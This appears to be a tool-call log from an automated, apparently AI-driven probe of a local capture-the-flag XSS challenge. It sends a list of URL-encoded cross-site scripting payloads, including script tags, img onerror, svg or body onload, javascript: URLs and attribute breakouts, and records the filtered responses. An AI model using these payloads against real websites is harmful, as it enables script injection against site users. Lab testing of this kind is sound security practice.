# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-2
- **Identifier**: xss_keyword_filter_probe
- **Call ID**: 3IdFG0pDAaYX6djwVzeVeUGdRAd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32782
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    |TOOL_PARAM_paths_v29jkk|
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=javascript%3Aalert%28%27XSS%27%29
    /page?name=%3Ca%20href%3D%27javascript%3Aalert%28%22XSS%22%29%27%3EXSS%3C%2Fa%3E
    /page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E
    /page?name=%22-alert%281%29-%22
    |TOOL_PARAM_paths_END_v29jkk|
redirect-times: 0
regexp-match: TypeError|flag|success|XSS
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/10] |TOOL_PARAM_paths_v29jkk| -> Status: 404, Size: 232 bytes
[info] [5/10] /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 1019 bytes
[info] [6/10] /page?name=javascript%3Aalert%28%27XSS%27%29 -> Status: 200, Size: 1018 bytes
[info] [3/10] /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 1025 bytes
[info] [2/10] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 1020 bytes
[info] [10/10] |TOOL_PARAM_paths_END_v29jkk| -> Status: 404, Size: 232 bytes
[info] [4/10] /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 1018 bytes
[info] [8/10] /page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E -> Status: 200, Size: 1029 bytes
[info] [7/10] /page?name=%3Ca%20href%3D%27javascript%3Aalert%28%22XSS%22%29%27%3EXSS%3C%2Fa%3E -> Status: 200, Size: 1032 bytes
[info] [9/10] /page?name=%22-alert%281%29-%22 -> Status: 200, Size: 1012 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Request #5: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #5: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #6: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #6: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #3: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #3: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #2: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #2: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #4: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #4: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #8: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #8: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #7: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #7: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #7: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #9: Found regexp 'TypeError|flag|success|XSS' in response
[info] Request #9: Found regexp 'TypeError|flag|success|XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1453906015.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #1 ---
Path: |TOOL_PARAM_paths_v29jkk|
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:38 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #5 ---
Path: /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 1019 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:40 GMT
Content-Length: 1019


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="ody onload=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="ody onload=alert()>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="ody onload=alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=javascript%3Aalert%28%27XSS%27%29
Status: 200
Size: 1018 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:40 GMT
Content-Length: 1018


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="javascript:alert()">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="javascript:alert()">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="javascript:alert()">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 1025 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:40 GMT
Content-Length: 1025


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="mg src=x onerror=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="mg src=x onerror=alert()>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="mg src=x onerror=alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 1020 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:40 GMT
Content-Length: 1020


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="cript>alert()script>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="cript>alert()script>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="cript>alert()script>">
  24 |                 </form>
  25 |             </div>


--- Request #10 ---
Path: |TOOL_PARAM_paths_END_v29jkk|
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:40 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 1018 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:42 GMT
Content-Length: 1018


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="vg onload=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="vg onload=alert()>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="vg onload=alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #8 ---
Path: /page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E
Status: 200
Size: 1029 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:43 GMT
Content-Length: 1029


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="frame src=javascript:alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="frame src=javascript:alert()>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="frame src=javascript:alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #7 ---
Path: /page?name=%3Ca%20href%3D%27javascript%3Aalert%28%22XSS%22%29%27%3EXSS%3C%2Fa%3E
Status: 200
Size: 1032 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:43 GMT
Content-Length: 1032


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value=" href='javascript:alert()'>XSSa>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value=" href='javascript:alert()'>XSSa>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value=" href='javascript:alert()'>XSSa>">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value=" href='javascript:alert()'>XSSa>">
                                                                                                                          ^~~~  
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #9 ---
Path: /page?name=%22-alert%281%29-%22
Status: 200
Size: 1012 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 10:40:43 GMT
Content-Length: 1012


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value=""-alert(1)-"">
                </form>
            </div>
        </div>
    </html>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                            ^~~~~~~~~~                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value=""-alert(1)-"">
  24 |                 </form>
  25 |             </div>


Regexp Match [TypeError|flag|success|XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value=""-alert(1)-"">
  24 |                 </form>
  25 |             </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      |TOOL_PARAM_paths_v29jkk|                          404      232       
[info] 5      /page?name=%3Cbody%20onload%3Dalert%28%27XSS%...   200      1019      
[info] 6      /page?name=javascript%3Aalert%28%27XSS%27%29       200      1018      
[info] 3      /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert...   200      1025      
[info] 2      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      1020      
[info] 10     |TOOL_PARAM_paths_END_v29jkk|                      404      232       
[info] 4      /page?name=%3Csvg%20onload%3Dalert%28%27XSS%2...   200      1018      
[info] 8      /page?name=%3Ciframe%20src%3Djavascript%3Aale...   200      1029      
[info] 7      /page?name=%3Ca%20href%3D%27javascript%3Aaler...   200      1032      
[info] 9      /page?name=%22-alert%281%29-%22                    200      1012      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
